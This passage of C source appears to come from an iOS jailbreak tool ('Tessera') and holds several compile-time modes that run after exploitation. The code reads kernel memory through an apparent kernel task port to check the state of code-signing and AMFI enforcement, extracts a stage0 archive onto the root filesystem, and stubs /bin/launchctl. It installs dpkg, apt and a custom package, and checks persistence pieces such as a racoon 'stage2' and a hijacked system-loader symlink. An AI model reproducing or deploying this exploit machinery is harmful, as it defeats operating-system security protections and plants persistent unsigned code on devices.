            "com.apple.springboard-imagecache", "SpringBoardIconCache",
            "com.apple.IconsCache"
        };
        tf_mlog("fix: purge-only mode (lsd/SpringBoard restart happens at reboot)");
        int r = tf_purge_caches("/var/mobile/Library/Caches", pref, 5);
        snprintf(l, sizeof l, "fix: purge /var/mobile/Library/Caches removed=%d", r);
        tf_mlog(l);
        /* icon state cache lives in /var/mobile/Library/SpringBoard */
        const char *pref2[] = { "IconState.plist", "IconState" };
        r = tf_purge_caches("/var/mobile/Library/SpringBoard", pref2, 2);
        snprintf(l, sizeof l, "fix: purge SpringBoard dir removed=%d", r);
        tf_mlog(l);
    }
    sleep(2);
    {
        char l[400];
        struct stat stt;
        snprintf(l, sizeof l, "fix: caches now ls=%d iconcache=%d",
                 stat("/var/mobile/Library/Caches/com.apple.LaunchServices", &stt) == 0 ||
                 stat("/var/mobile/Library/Caches/com.apple.LaunchServices-1.csstore", &stt) == 0,
                 stat("/var/mobile/Library/Caches/com.apple.springboard-imagecache-icons", &stt) == 0);
        tf_mlog(l);
        tf_mlog("fix: done; holding");
    }
    sleep(8);
    while (1) sleep(1);
#endif
#if TESSERA_ICONCHK
    g_netlog_on = 1;
    {
        char l[1500];
        snprintf(l, sizeof l, "ic: uid=%u", (unsigned)getuid());
        tf_mlog(l);
        {
            DIR *d = opendir("/Applications");
            if (!d) { snprintf(l, sizeof l, "ic: /Applications NO errno=%d", errno); tf_mlog(l); }
            else {
                char buf[700]; buf[0] = 0; struct dirent *de; int n = 0;
                while ((de = readdir(d)) != NULL) {
                    if (de->d_name[0] == '.') continue;
                    if (strlen(buf) + strlen(de->d_name) + 2 < sizeof buf) { strcat(buf, de->d_name); strcat(buf, " "); }
                    n++;
                }
                closedir(d);
                snprintf(l, sizeof l, "ic: /Applications n=%d %.660s", n, buf);
                tf_mlog(l);
            }
        }
        {
            const char *pp = "/var/mobile/Library/Caches/com.apple.mobile.installation.plist";
            int fd = open(pp, O_RDONLY);
            struct stat stt;
            int ok = stat(pp, &stt) == 0;
            snprintf(l, sizeof l, "ic: installplist ok=%d size=%ld", ok, ok ? (long)stt.st_size : -1L);
            tf_mlog(l);
            if (fd >= 0) {
                long sz = (long)stt.st_size;
                if (sz > 8 * 1024 * 1024) sz = 8 * 1024 * 1024;
                char *b = malloc((size_t)sz + 1);
                if (b) {
                    ssize_t rn = read(fd, b, (size_t)sz);
                    if (rn < 0) rn = 0;
                    b[rn] = 0;
                    snprintf(l, sizeof l, "ic: plist has bundle=%d path=%d bytes=%ld",
                             strstr(b, "com.breakfast.app") != NULL,
                             strstr(b, "Breakfast.app") != NULL, (long)rn);
                    tf_mlog(l);
                    free(b);
                }
                close(fd);
            }
            DIR *d = opendir("/var/mobile/Library/Caches");
            if (d) {
                char buf[500]; buf[0] = 0; struct dirent *de;
                while ((de = readdir(d)) != NULL) {
                    if (strstr(de->d_name, "LaunchServices") == NULL) continue;
                    if (strlen(buf) + strlen(de->d_name) + 2 < sizeof buf) { strcat(buf, de->d_name); strcat(buf, " "); }
                }
                closedir(d);
                snprintf(l, sizeof l, "ic: launchservices %.460s", buf);
                tf_mlog(l);
            }
        }
        {
            const char *lg = "/var/root/tessera_ic.log";
            unlink(lg);
            int ec = -1;
            char *a1[] = { "/bin/ps", "-A", "-o", "pid,comm", NULL };
            int r = tf_run(a1, lg, &ec);
            snprintf(l, sizeof l, "ic: ps -A -o r=%d exit=%d", r, ec);
            tf_mlog(l);
            char *a2[] = { "/var/mobile/Media/killall", NULL };
            r = tf_run(a2, lg, &ec);
            snprintf(l, sizeof l, "ic: killall probe r=%d exit=%d (2=ran, usage)", r, ec);
            tf_mlog(l);
            tf_logtail("ic", lg, 900);
        }
        tf_mlog("ic: done; holding");
    }
    sleep(10);
    while (1) sleep(1);
#endif
#if TESSERA_POSTCHECK
    g_netlog_on = 1;
    {
        char l[700];
        uint32_t ks = kslide_of(kb);
        uint32_t pe = 0, m0 = 0, m4 = 0, am = 0, cs = 0, cfg = 0;
        kvread32(tp, ks + 0x803fe20cu, &pe);
        kread32(tp, kb, 0x80cca184u, &m0);
        kread32(tp, kb, 0x80cca188u, &m4);
        kread32(tp, kb, 0x807ea040u, &am);
        kread32(tp, kb, P_CSOPS, &cs);
        kvread32(tp, ks + 0x80454a68u, &cfg);
        snprintf(l, sizeof l, "up: uid=%u pe=%u map=%08x %08x amfi=%08x csops=%08x peic=%08x",
                 (unsigned)getuid(), pe, m0, m4, am, cs, cfg);
        tf_mlog(l);
        {
            const char *keys[] = { "/usr/bin/dpkg", "/bin/bash", "/bin/launchctl",
                                   "/usr/libexec/breakfast/breakfast-helper",
                                   "/Applications/Breakfast.app/Info.plist",
                                   "/etc/racoon/stage2",
                                   "/var/db/com.apple.xpc.launchd/disabled.plist" };
            for (unsigned i = 0; i < sizeof keys / sizeof keys[0]; i++) {
                struct stat stt;
                int ok = lstat(keys[i], &stt) == 0;
                snprintf(l, sizeof l, "up: %s %s size=%ld mode=%o uid=%u", keys[i], ok ? "yes" : "NO",
                         ok ? (long)stt.st_size : -1L, ok ? (unsigned)(stt.st_mode & 07777) : 0u,
                         ok ? (unsigned)stt.st_uid : 0u);
                tf_mlog(l);
            }
            char lb[512]; ssize_t n = readlink("/usr/libexec/wifiFirmwareLoaderLegacy", lb, sizeof lb - 1);
            if (n < 0) n = 0; lb[n] = 0;
            snprintf(l, sizeof l, "up: loader -> %s", lb);
            tf_mlog(l);
        }
        {
            const char *lg = "/var/root/tessera_up.log";
            unlink(lg);
            int ec = -1;
            char *a1[] = { "/usr/bin/dpkg", "--version", NULL };
            int r = tf_run(a1, lg, &ec);
            snprintf(l, sizeof l, "up: dpkg --version r=%d exit=%d", r, ec);
            tf_mlog(l);
            ec = -1;
            char *a2[] = { "/bin/bash", "-c", "echo up-bash-ok", NULL };
            r = tf_run(a2, lg, &ec);
            snprintf(l, sizeof l, "up: bash r=%d exit=%d", r, ec);
            tf_mlog(l);
            tf_logtail("up", lg, 200);
        }
        {
            DIR *d = opendir("/var/root/procyon/logs");
            if (!d) {
                snprintf(l, sizeof l, "up: procyon logs NO errno=%d", errno);
                tf_mlog(l);
            } else {
                struct dirent *de; int n = 0;
                while ((de = readdir(d)) != NULL && n < 5) {
                    if (de->d_name[0] == '.') continue;
                    char fp[400]; snprintf(fp, sizeof fp, "/var/root/procyon/logs/%s", de->d_name);
                    int fd = open(fp, O_RDONLY);
                    if (fd < 0) continue;
                    char b[900]; ssize_t rn = read(fd, b, sizeof b - 1);
                    close(fd);
                    if (rn < 0) rn = 0; b[rn] = 0;
                    for (ssize_t i = 0; i < rn; i++) if (b[i] == '\n' || b[i] == '\r') b[i] = ' ';
                    snprintf(l, sizeof l, "up: log %s: %.600s", de->d_name, b);
                    tf_mlog(l);
                    n++;
                }
                if (n == 0) tf_mlog("up: procyon logs dir empty");
                closedir(d);
            }
        }
        tf_mlog("up: done; holding");
    }
    sleep(10);
    while (1) sleep(1);
#endif
#if TESSERA_PREFLIGHT
    g_netlog_on = 1;
    {
        char l[600], h1[65], h2[65], s2[65];
        const char *lg = "/var/root/tessera_pre.log";
        unlink(lg);
        snprintf(l, sizeof l, "pf: uid=%u euid=%u", (unsigned)getuid(), (unsigned)geteuid());
        tf_mlog(l);
        /* ownership + mode of the files that decide the next boot */
        {
            const char *keys[] = { "/usr/libexec/breakfast/breakfast-helper",
                                   "/bin/launchctl", "/usr/bin/dpkg", "/var/lib/dpkg/status",
                                   "/etc/racoon/stage2", "/var/root/procyon/stage3.bin",
                                   "/usr/libexec/wifiFirmwareLoaderLegacy_orig",
                                   "/var/db/com.apple.xpc.launchd/disabled.plist",
                                   "/var/db/com.apple.xpc.launchd/disabled_orig.plist",
                                   "/Applications/Breakfast.app/Info.plist",
                                   "/etc/apt/sources.list.d/breakfast.list" };
            for (unsigned i = 0; i < sizeof keys / sizeof keys[0]; i++) {
                struct stat stt;
                int ok = lstat(keys[i], &stt) == 0;
                snprintf(l, sizeof l, "pf: %s %s size=%ld mode=%o uid=%u gid=%u",
                         keys[i], ok ? "yes" : "NO", ok ? (long)stt.st_size : -1L,
                         ok ? (unsigned)(stt.st_mode & 07777) : 0u,
                         ok ? (unsigned)stt.st_uid : 0u, ok ? (unsigned)stt.st_gid : 0u);
                tf_mlog(l);
            }
            char lb[512]; ssize_t n = readlink("/usr/libexec/wifiFirmwareLoaderLegacy", lb, sizeof lb - 1);
            if (n < 0) n = 0; lb[n] = 0;
            snprintf(l, sizeof l, "pf: loader -> %s", lb);
            tf_mlog(l);
            n = readlink("/etc/racoon/racoon.conf", lb, sizeof lb - 1);
            if (n < 0) n = 0; lb[n] = 0;
            snprintf(l, sizeof l, "pf: racoon.conf -> %s", lb);
            tf_mlog(l);
        }
        /* disabled plists identical + stage hashes */
        {
            int r1 = tf_sha256_path("/var/db/com.apple.xpc.launchd/disabled.plist", h1);
            int r2 = tf_sha256_path("/var/db/com.apple.xpc.launchd/disabled_orig.plist", h2);
            snprintf(l, sizeof l, "pf: disabled same=%d %s %s", r1 == 0 && r2 == 0 && strcmp(h1, h2) == 0,
                     r1 == 0 ? h1 : "-", r2 == 0 ? h2 : "-");
            tf_mlog(l);
            int r3 = tf_sha256_path("/etc/racoon/stage2", s2);
            snprintf(l, sizeof l, "pf: stage2 sha ok=%d %s", r3 == 0 &&
                     strcmp(s2, "2af216651b4efab2ce62f630054cd9df0abcd5c76ace821ae695f3299b68e20b") == 0,
                     r3 == 0 ? s2 : "-");
            tf_mlog(l);
        }
        /* dpkg updates dir + lock */
        {
            DIR *d = opendir("/var/lib/dpkg/updates");
            if (!d) {
                snprintf(l, sizeof l, "pf: updates dir NO errno=%d", errno);
                tf_mlog(l);
            } else {
                char buf[300]; buf[0] = 0; struct dirent *de; int n = 0;
                while ((de = readdir(d)) != NULL) {
                    if (de->d_name[0] == '.') continue;
                    if (strlen(buf) + strlen(de->d_name) + 2 < sizeof buf) { strcat(buf, de->d_name); strcat(buf, " "); }
                    n++;
                }
                closedir(d);
                snprintf(l, sizeof l, "pf: updates n=%d %.260s", n, buf);
                tf_mlog(l);
            }
            struct stat stt;
            snprintf(l, sizeof l, "pf: dpkg lock exists=%d", lstat("/var/lib/dpkg/lock", &stt) == 0);
            tf_mlog(l);
        }
        /* logs from this boot */
        {
            DIR *d = opendir("/var/root/procyon/logs");
            if (!d) {
                snprintf(l, sizeof l, "pf: procyon logs NO errno=%d", errno);
                tf_mlog(l);
            } else {
                struct dirent *de; int n = 0;
                while ((de = readdir(d)) != NULL && n < 4) {
                    if (de->d_name[0] == '.') continue;
                    char fp[400]; snprintf(fp, sizeof fp, "/var/root/procyon/logs/%s", de->d_name);
                    struct stat stt; lstat(fp, &stt);
                    snprintf(l, sizeof l, "pf: log %s size=%ld", de->d_name, (long)stt.st_size);
                    tf_mlog(l);
                    n++;
                }
                if (n == 0) tf_mlog("pf: procyon logs dir empty");
                closedir(d);
            }
        }
        /* bash + sh functional (load_daemons will use them next boot) */
        {
            int ec = -1;
            char *a1[] = { "/bin/bash", "-c", "echo bash-ok; /bin/sh -c 'echo sh-ok'", NULL };
            int r = tf_run(a1, lg, &ec);
            snprintf(l, sizeof l, "pf: bash test r=%d exit=%d", r, ec);
            tf_mlog(l);
            tf_logtail("pf", lg, 200);
        }
        /* durability */
        {
            const char *keys[] = { "/var/lib/dpkg/status", "/bin/launchctl", "/etc/racoon/stage2",
                                   "/usr/bin/dpkg", "/usr/libexec/breakfast/breakfast-helper" };
            int ok = 0;
            for (unsigned i = 0; i < sizeof keys / sizeof keys[0]; i++) {
                int fd = open(keys[i], O_RDONLY);
                if (fd >= 0) { if (fsync(fd) == 0) ok++; close(fd); }
            }
            const char *dirs[] = { "/var/lib/dpkg", "/bin", "/usr/bin", "/private/var", "/" };
            int dok = 0;
            for (unsigned i = 0; i < sizeof dirs / sizeof dirs[0]; i++) {
                int fd = open(dirs[i], O_RDONLY);
                if (fd >= 0) { if (fsync(fd) == 0) dok++; close(fd); }
            }
            sync();
            snprintf(l, sizeof l, "pf: fsync files=%d/%u dirs=%d/%u sync done",
                     ok, (unsigned)(sizeof keys / sizeof keys[0]), dok,
                     (unsigned)(sizeof dirs / sizeof dirs[0]));
            tf_mlog(l);
        }
        /* dpkg audit */
        {
            int ec = -1;
            char *a1[] = { "/usr/bin/dpkg", "--audit", NULL };
            int r = tf_run(a1, lg, &ec);
            snprintf(l, sizeof l, "pf: dpkg --audit r=%d exit=%d", r, ec);
            tf_mlog(l);
        }
        tf_mlog("pf: done; holding");
    }
    sleep(10);
    while (1) sleep(1);
#endif
#if TESSERA_BOOTSTRAP3
    g_netlog_on = 1;
    {
        char l[400];
        const char *lg = "/var/root/tessera_dpkg.log";
        int ec = -1, r;
        char *a1[] = { "/usr/bin/dpkg", "-i",
            "/var/mobile/Media/debs/com.breakfast.app.deb", NULL };
        r = tf_run(a1, lg, &ec);
        snprintf(l, sizeof l, "b3: dpkg -i breakfast r=%d exit=%d", r, ec);
        tf_mlog(l);
        {
            const char *keys[] = { "/usr/libexec/breakfast/breakfast-helper",
                                   "/etc/apt/sources.list.d/breakfast.list",
                                   "/Applications/Breakfast.app/Info.plist",
                                   "/usr/libexec/wifiFirmwareLoaderLegacy_orig",
                                   "/etc/racoon/stage2",
                                   "/var/db/com.apple.xpc.launchd/disabled.plist",
                                   "/var/db/com.apple.xpc.launchd/disabled_orig.plist",
                                   "/bin/launchctl" };
            for (unsigned i = 0; i < sizeof keys / sizeof keys[0]; i++) {
                struct stat stt;
                int ok = lstat(keys[i], &stt) == 0;
                snprintf(l, sizeof l, "b3: %s %s size=%ld mode=%o", keys[i], ok ? "yes" : "NO",
                         ok ? (long)stt.st_size : -1L, ok ? (unsigned)(stt.st_mode & 07777) : 0u);
                tf_mlog(l);
            }
            char lb[512]; ssize_t n = readlink("/usr/libexec/wifiFirmwareLoaderLegacy", lb, sizeof lb - 1);
            if (n < 0) n = 0; lb[n] = 0;
            snprintf(l, sizeof l, "b3: loader link -> %s", lb);
            tf_mlog(l);
            n = readlink("/etc/racoon/racoon.conf", lb, sizeof lb - 1);
            if (n < 0) n = 0; lb[n] = 0;
            snprintf(l, sizeof l, "b3: racoon.conf link -> %s", lb);
            tf_mlog(l);
        }
        {
            char *a2[] = { "/usr/bin/dpkg-query", "-s", "com.breakfast.app", NULL };
            r = tf_run(a2, lg, &ec);
            snprintf(l, sizeof l, "b3: dpkg-query breakfast r=%d exit=%d", r, ec);
            tf_mlog(l);
        }
        tf_logtail("b3", lg, 1600);
        tf_mlog("b3: done; holding");
    }
    sleep(10);
    while (1) sleep(1);
#endif
#if TESSERA_BOOTSTRAP2
    g_netlog_on = 1;
    {
        char l[400];
        const char *lg = "/var/root/tessera_dpkg.log";
        /* dpkg's iOS build requires launchctl on PATH; stub it so the
           dependency check passes. It is never relied on for real work. */
        {
            int fd = open("/bin/launchctl", O_CREAT | O_WRONLY | O_TRUNC, 0755);
            int e1 = errno;
            ssize_t w = -1;
            if (fd >= 0) { w = write(fd, "#!/bin/sh\nexit 0\n", 17); fsync(fd); close(fd); }
            chmod("/bin/launchctl", 0755);
            struct stat stt;
            int ok = stat("/bin/launchctl", &stt) == 0;
            snprintf(l, sizeof l, "b2: stub fd=%d errno=%d write=%ld ok=%d mode=%o", fd, e1, (long)w,
                     ok, ok ? (unsigned)(stt.st_mode & 07777) : 0u);
            tf_mlog(l);
        }
        {
            const char *keys[] = { "/usr/bin/dpkg", "/bin/sh", "/bin/bash", "/var/lib/dpkg/status" };
            for (unsigned i = 0; i < sizeof keys / sizeof keys[0]; i++) {
                struct stat stt;
                snprintf(l, sizeof l, "b2: %s %d size=%ld", keys[i], stat(keys[i], &stt) == 0,
                         stat(keys[i], &stt) == 0 ? (long)stt.st_size : -1L);
                tf_mlog(l);
            }
        }
        int ec = -1, r;
        char *a1[] = { "/usr/bin/dpkg", "-i",
            "/var/mobile/Media/debs/gnupg_1.4.8-4_iphoneos-arm.deb",
            "/var/mobile/Media/debs/berkeleydb_4.6.21-5_iphoneos-arm.deb", NULL };
        r = tf_run(a1, lg, &ec);
        snprintf(l, sizeof l, "b2: dpkg -i A r=%d exit=%d", r, ec);
        tf_mlog(l);
        if (r == 0 && ec == 0) {
            char *a2[] = { "/usr/bin/dpkg", "-i",
                "/var/mobile/Media/debs/apt7-lib_0.7.25.3-14_iphoneos-arm.deb",
                "/var/mobile/Media/debs/apt7-key_0.7.25.3-3_iphoneos-arm.deb",
                "/var/mobile/Media/debs/apt7_0.7.25.3-9_iphoneos-arm.deb", NULL };
            r = tf_run(a2, lg, &ec);
            snprintf(l, sizeof l, "b2: dpkg -i B r=%d exit=%d", r, ec);
            tf_mlog(l);
            if (r == 0 && ec == 0) {
                char *a3[] = { "/usr/bin/apt-get", "--version", NULL };
                r = tf_run(a3, lg, &ec);
                snprintf(l, sizeof l, "b2: apt-get --version r=%d exit=%d", r, ec);
                tf_mlog(l);
                if (r == 0 && ec == 0) {
                    char *a4[] = { "/usr/bin/dpkg", "-i",
                        "/var/mobile/Media/debs/com.breakfast.app.deb", NULL };
                    r = tf_run(a4, lg, &ec);
                    snprintf(l, sizeof l, "b2: dpkg -i breakfast r=%d exit=%d", r, ec);
                    tf_mlog(l);
                }
            }
        }
        char *a5[] = { "/usr/bin/dpkg", "--audit", NULL };
        r = tf_run(a5, lg, &ec);
        snprintf(l, sizeof l, "b2: dpkg --audit r=%d exit=%d", r, ec);
        tf_mlog(l);
        {
            const char *keys[] = { "/usr/libexec/breakfast/breakfast-helper",
                                   "/etc/apt/sources.list.d/breakfast.list",
                                   "/Applications/Breakfast.app",
                                   "/usr/bin/apt-get", "/usr/bin/apt" };
            for (unsigned i = 0; i < sizeof keys / sizeof keys[0]; i++) {
                struct stat stt;
                int ok = stat(keys[i], &stt) == 0;
                snprintf(l, sizeof l, "b2: %s %s size=%ld mode=%o", keys[i], ok ? "yes" : "NO",
                         ok ? (long)stt.st_size : -1L, ok ? (unsigned)(stt.st_mode & 07777) : 0u);
                tf_mlog(l);
            }
        }
        tf_logtail("b2", lg, 3600);
        tf_mlog("b2: done; holding");
    }
    sleep(10);
    while (1) sleep(1);
#endif
#if TESSERA_BOOTSTRAP
    g_netlog_on = 1;
    {
        char l[400], hx[65];
        uint32_t ks = kslide_of(kb);
        uint32_t pe = 0, m0 = 0, am = 0, cs = 0;
        kvread32(tp, ks + 0x803fe20cu, &pe);
        kread32(tp, kb, 0x80cca184u, &m0);
        kread32(tp, kb, 0x807ea040u, &am);
        kread32(tp, kb, P_CSOPS, &cs);
        snprintf(l, sizeof l, "bootst: uid=%u pe=%u map=%08x amfi=%08x csops=%08x",
                 (unsigned)getuid(), pe, m0, am, cs);
        tf_mlog(l);
        /* 1. rootfs write probe */
        {
            int fd = open("/.tessera_probe", O_CREAT | O_WRONLY | O_TRUNC, 0644);
            int e1 = errno;
            ssize_t w = (fd >= 0) ? write(fd, "tessera", 7) : -1;
            int e2 = errno;
            if (fd >= 0) { fsync(fd); close(fd); }
            snprintf(l, sizeof l, "bootst: probe fd=%d errno=%d write=%ld errno2=%d",
                     fd, e1, (long)w, e2);
            tf_mlog(l);
            if (fd >= 0) unlink("/.tessera_probe");
        }
        /* 2. stage0 image */
        {
            const char *sp = "/var/mobile/Media/stage0.tar";
            struct stat stt;
            int ok = stat(sp, &stt) == 0;
            snprintf(l, sizeof l, "bootst: stage0 %s %s size=%ld", sp, ok ? "yes" : "NO",
                     ok ? (long)stt.st_size : -1L);
            tf_mlog(l);
            int hr = tf_sha256_path(sp, hx);
            snprintf(l, sizeof l, "bootst: stage0 sha %s", hr == 0 ? hx : "-");
            tf_mlog(l);
        }
        /* 3. extract to / */
        {
            int ue0 = g_untar_errors, uf0 = g_untar_fsync_errors;
            g_untar_skip_danger = 0;
            g_untar_skip_var = 0;
            g_untar_skip_boot_links = 1;
            g_untar_only_boot_links = 0;
            g_untar_only_danger = 0;
            int r = extract_tgz("/var/mobile/Media/stage0.tar", "");
            g_untar_skip_boot_links = 0;
            snprintf(l, sizeof l, "bootst: extract rc=%d errs=%d fsync=%d",
                     r, g_untar_errors - ue0, g_untar_fsync_errors - uf0);
            tf_mlog(l);
        }
        /* 4. verify key files */
        {
            const char *keys[] = { "/usr/bin/dpkg", "/bin/bash", "/bin/sh", "/bin/tar",
                                   "/var/lib/dpkg/status", "/usr/lib/libncurses.5.dylib" };
            for (unsigned i = 0; i < sizeof keys / sizeof keys[0]; i++) {
                struct stat stt;
                int ok = stat(keys[i], &stt) == 0;
                snprintf(l, sizeof l, "bootst: %s %s size=%ld mode=%o", keys[i], ok ? "yes" : "NO",
                         ok ? (long)stt.st_size : -1L, ok ? (unsigned)(stt.st_mode & 07777) : 0u);
                tf_mlog(l);
            }
        }
        /* 5. dpkg --version */
        {
            const char *lg = "/var/root/tessera_dpkg.log";
            int ec = -1;
            char *a1[] = { "/usr/bin/dpkg", "--version", NULL };
            int r = tf_run(a1, lg, &ec);
            snprintf(l, sizeof l, "bootst: dpkg --version r=%d exit=%d", r, ec);
            tf_mlog(l);
            if (r == 0 && ec == 0) {
                char *a2[] = { "/usr/bin/dpkg", "-i",
                    "/var/mobile/Media/debs/gnupg_1.4.8-4_iphoneos-arm.deb",
                    "/var/mobile/Media/debs/berkeleydb_4.6.21-5_iphoneos-arm.deb", NULL };
                r = tf_run(a2, lg, &ec);
                snprintf(l, sizeof l, "bootst: dpkg -i A r=%d exit=%d", r, ec);
                tf_mlog(l);
                char *a3[] = { "/usr/bin/dpkg", "-i",
                    "/var/mobile/Media/debs/apt7-lib_0.7.25.3-14_iphoneos-arm.deb",
                    "/var/mobile/Media/debs/apt7-key_0.7.25.3-3_iphoneos-arm.deb",
                    "/var/mobile/Media/debs/apt7_0.7.25.3-9_iphoneos-arm.deb", NULL };
                r = tf_run(a3, lg, &ec);
                snprintf(l, sizeof l, "bootst: dpkg -i B r=%d exit=%d", r, ec);
                tf_mlog(l);
                char *a4[] = { "/usr/bin/dpkg", "--audit", NULL };
                r = tf_run(a4, lg, &ec);
                snprintf(l, sizeof l, "bootst: dpkg --audit r=%d exit=%d", r, ec);
                tf_mlog(l);
                char *a5[] = { "/usr/bin/apt-get", "--version", NULL };
                r = tf_run(a5, lg, &ec);
                snprintf(l, sizeof l, "bootst: apt-get --version r=%d exit=%d", r, ec);
                tf_mlog(l);
            }
            {
                int fd = open(lg, O_RDONLY);
                if (fd >= 0) {
                    char b[1500]; ssize_t rn = read(fd, b, sizeof b - 1);
                    close(fd);
                    if (rn < 0) rn = 0;
                    b[rn] = 0;
                    for (ssize_t i = 0; i < rn; i++) if (b[i] == '\n' || b[i] == '\r') b[i] = ' ';
                    snprintf(l, sizeof l, "bootst: log %.1200s", b);
                    tf_mlog(l);
                }
            }
        }
        tf_mlog("bootst: done; holding");
    }
    sleep(10);
    while (1) sleep(1);
#endif
#if TESSERA_EXEC2
    g_netlog_on = 1;
    {
        char l[700];
        uint32_t ks = kslide_of(kb);
        uint32_t pe = 0, m0 = 0, m4 = 0, am = 0, cs = 0;
        kvread32(tp, ks + 0x803fe20cu, &pe);
        kread32(tp, kb, 0x80cca184u, &m0);
        kread32(tp, kb, 0x80cca188u, &m4);
        kread32(tp, kb, 0x807ea040u, &am);
        kread32(tp, kb, P_CSOPS, &cs);
        snprintf(l, sizeof l, "exec2: uid=%u pe=%u map=%08x %08x amfi=%08x csops=%08x",
                 (unsigned)getuid(), pe, m0, m4, am, cs);
        tf_mlog(l);
        const char *dirs[] = { "/bin", "/usr/bin", "/usr/sbin", "/usr/libexec" };
        for (unsigned i = 0; i < 4; i++) {
            DIR *d = opendir(dirs[i]);
            if (!d) {
                snprintf(l, sizeof l, "exec2: dir %s NO errno=%d", dirs[i], errno);
                tf_mlog(l);
                continue;
            }
            char buf[430]; buf[0] = 0;
            struct dirent *de; int n = 0;
            while ((de = readdir(d)) != NULL && n < 300) {
                if (de->d_name[0] == '.') continue;
                size_t bl = strlen(buf), nl = strlen(de->d_name);
                if (bl + nl + 2 >= sizeof buf) { strcat(buf, ",..."); break; }
                if (bl) strcat(buf, ",");
                strcat(buf, de->d_name);
                n++;
            }
            closedir(d);
            snprintf(l, sizeof l, "exec2: dir %s n=%d %.430s", dirs[i], n, buf);
            tf_mlog(l);
        }
        const char *tgt = "/usr/libexec/wifiFirmwareLoaderLegacy_orig";
        struct stat stt;
        int ok = stat(tgt, &stt) == 0;
        snprintf(l, sizeof l, "exec2: target %s %s size=%ld mode=%o", tgt, ok ? "yes" : "NO",
                 ok ? (long)stt.st_size : -1L, ok ? (unsigned)(stt.st_mode & 07777) : 0u);
        tf_mlog(l);
        if (ok) {
            char *argv[2]; argv[0] = (char *)tgt; argv[1] = NULL;
            pid_t pid = 0;
            int pr = posix_spawn(&pid, tgt, NULL, NULL, argv, environ);
            snprintf(l, sizeof l, "exec2: spawn pr=%d errno=%d pid=%d", pr, errno, (int)pid);
            tf_mlog(l);
            if (pr == 0 && pid > 0) {
                int ws = 0, wr = -1, spins = 0;
                while (spins < 100) {
                    wr = waitpid(pid, &ws, WNOHANG);
                    if (wr == pid || (wr < 0 && errno != EINTR)) break;
                    usleep(100000); spins++;
                }
                snprintf(l, sizeof l, "exec2: wait wr=%d ws=0x%x exited=%d code=%d sig=%d spins=%d",
                         wr, (unsigned)ws, WIFEXITED(ws),
                         WIFEXITED(ws) ? WEXITSTATUS(ws) : -1,
                         WIFSIGNALED(ws) ? WTERMSIG(ws) : 0, spins);
                tf_mlog(l);
            }
        }
        tf_mlog("exec2: done; holding");
    }
    sleep(8);
    while (1) sleep(1);
#endif
#if TESSERA_EXECCHECK
    g_netlog_on = 1;
    {
        char l[400];
        uint32_t ks = kslide_of(kb);
        uint32_t pe = 0, m0 = 0, m4 = 0, am = 0, cfg = 0, cs = 0, lv = 0;
        kvread32(tp, ks + 0x803fe20cu, &pe);
        kread32(tp, kb, 0x80cca184u, &m0);
        kread32(tp, kb, 0x80cca188u, &m4);
        kread32(tp, kb, 0x807ea040u, &am);
        kvread32(tp, ks + 0x80454a68u, &cfg);
        kread32(tp, kb, P_CSOPS, &cs);
        kread32(tp, kb, P_CS_REQUIRE_LV, &lv);
        snprintf(l, sizeof l, "exec: pe=%u map=%08x %08x amfi=%08x csops=%08x lv=%08x peic=%08x uid=%u",
                 pe, m0, m4, am, cs, lv, cfg, (unsigned)getuid());
        tf_mlog(l);
        const char *tools[] = {
            "/bin/launchctl", "/usr/bin/launchctl", "/bin/killall", "/usr/bin/killall",
            "/usr/bin/dpkg", "/bin/bash", "/usr/bin/tar", "/usr/bin/apt-get",
            "/usr/bin/procyon", "/var/root/procyon/stage3.bin", "/etc/racoon/stage2",
            "/usr/libexec/substrate", "/usr/libexec/sshd-keygen-wrapper",
        };
        const char *spawn_path = NULL;
        for (unsigned i = 0; i < sizeof tools / sizeof tools[0]; i++) {
            struct stat stt;
            int ok = stat(tools[i], &stt) == 0;
            snprintf(l, sizeof l, "exec: %s %s size=%ld mode=%o", tools[i],
                     ok ? "yes" : "NO", ok ? (long)stt.st_size : -1L,
                     ok ? (unsigned)(stt.st_mode & 07777) : 0u);
            tf_mlog(l);
            if (ok && !spawn_path &&
                (strcmp(tools[i], "/bin/launchctl") == 0 || strcmp(tools[i], "/usr/bin/launchctl") == 0))
                spawn_path = tools[i];
        }
        if (!spawn_path) spawn_path = "/bin/launchctl";
        {
            char *argv[2]; argv[0] = (char *)spawn_path; argv[1] = NULL;
            pid_t pid = 0;
            int pr = posix_spawn(&pid, spawn_path, NULL, NULL, argv, environ);
            snprintf(l, sizeof l, "exec: spawn %s pr=%d errno=%d pid=%d", spawn_path, pr, errno, (int)pid);
            tf_mlog(l);
            if (pr == 0 && pid > 0) {
                int ws = 0, wr = -1, spins = 0;
                while (spins < 50) {
                    wr = waitpid(pid, &ws, WNOHANG);
                    if (wr == pid || (wr < 0 && errno != EINTR)) break;
                    usleep(100000); spins++;
                }
                snprintf(l, sizeof l, "exec: wait wr=%d ws=0x%x exited=%d code=%d sig=%d spins=%d",
                         wr, (unsigned)ws, WIFEXITED(ws), WIFEXITED(ws) ? WEXITSTATUS(ws) : -1,
                         WIFSIGNALED(ws) ? WTERMSIG(ws) : 0, spins);
                tf_mlog(l);
            }
        }
        tf_mlog("exec: done; holding");
    }
    sleep(5);
    while (1) sleep(1);
#endif
#if TESSERA_STATECHECK
    g_netlog_on = 1;
    {
        char l[300], hx[65];
        uint32_t ks = kslide_of(kb);
        uint32_t pe = 0, m0 = 0, m4 = 0, mp = 0, am = 0, cfg = 0;
        kvread32(tp, ks + 0x803fe20cu, &pe);
        kread32(tp, kb, 0x80cca184u, &m0);
        kread32(tp, kb, 0x80cca188u, &m4);
        kread32(tp, kb, 0x801030e0u, &mp);
        kread32(tp, kb, 0x807ea040u, &am);
        kvread32(tp, ks + 0x80454a68u, &cfg);
        snprintf(l, sizeof l, "statecheck: proc_enforce=%u mapForIO=%08x %08x mount=%08x amfi=%08x peic=%08x",
                 pe, m0, m4, mp, am, cfg);
        tf_mlog(l);
        int hr = tf_sha256_path("/etc/racoon/stage2", hx);
        snprintf(l, sizeof l, "statecheck: stage2 losha=%s", hr == 0 ? hx : "-");
        tf_mlog(l);
        DIR *d = opendir("/var/root/procyon/logs");
        if (!d) {
            snprintf(l, sizeof l, "statecheck: logs dir missing errno=%d", errno);
            tf_mlog(l);
        } else {
            struct dirent *de; int n = 0;
            while ((de = readdir(d)) && n < 6) {
                if (de->d_name[0] == '.') continue;
                char fp[400]; snprintf(fp, sizeof fp, "/var/root/procyon/logs/%s", de->d_name);
                int fd = open(fp, O_RDONLY);
                if (fd < 0) continue;
                char b[1200]; ssize_t rn = read(fd, b, sizeof b - 1);
                close(fd);
                if (rn < 0) rn = 0; b[rn] = 0;
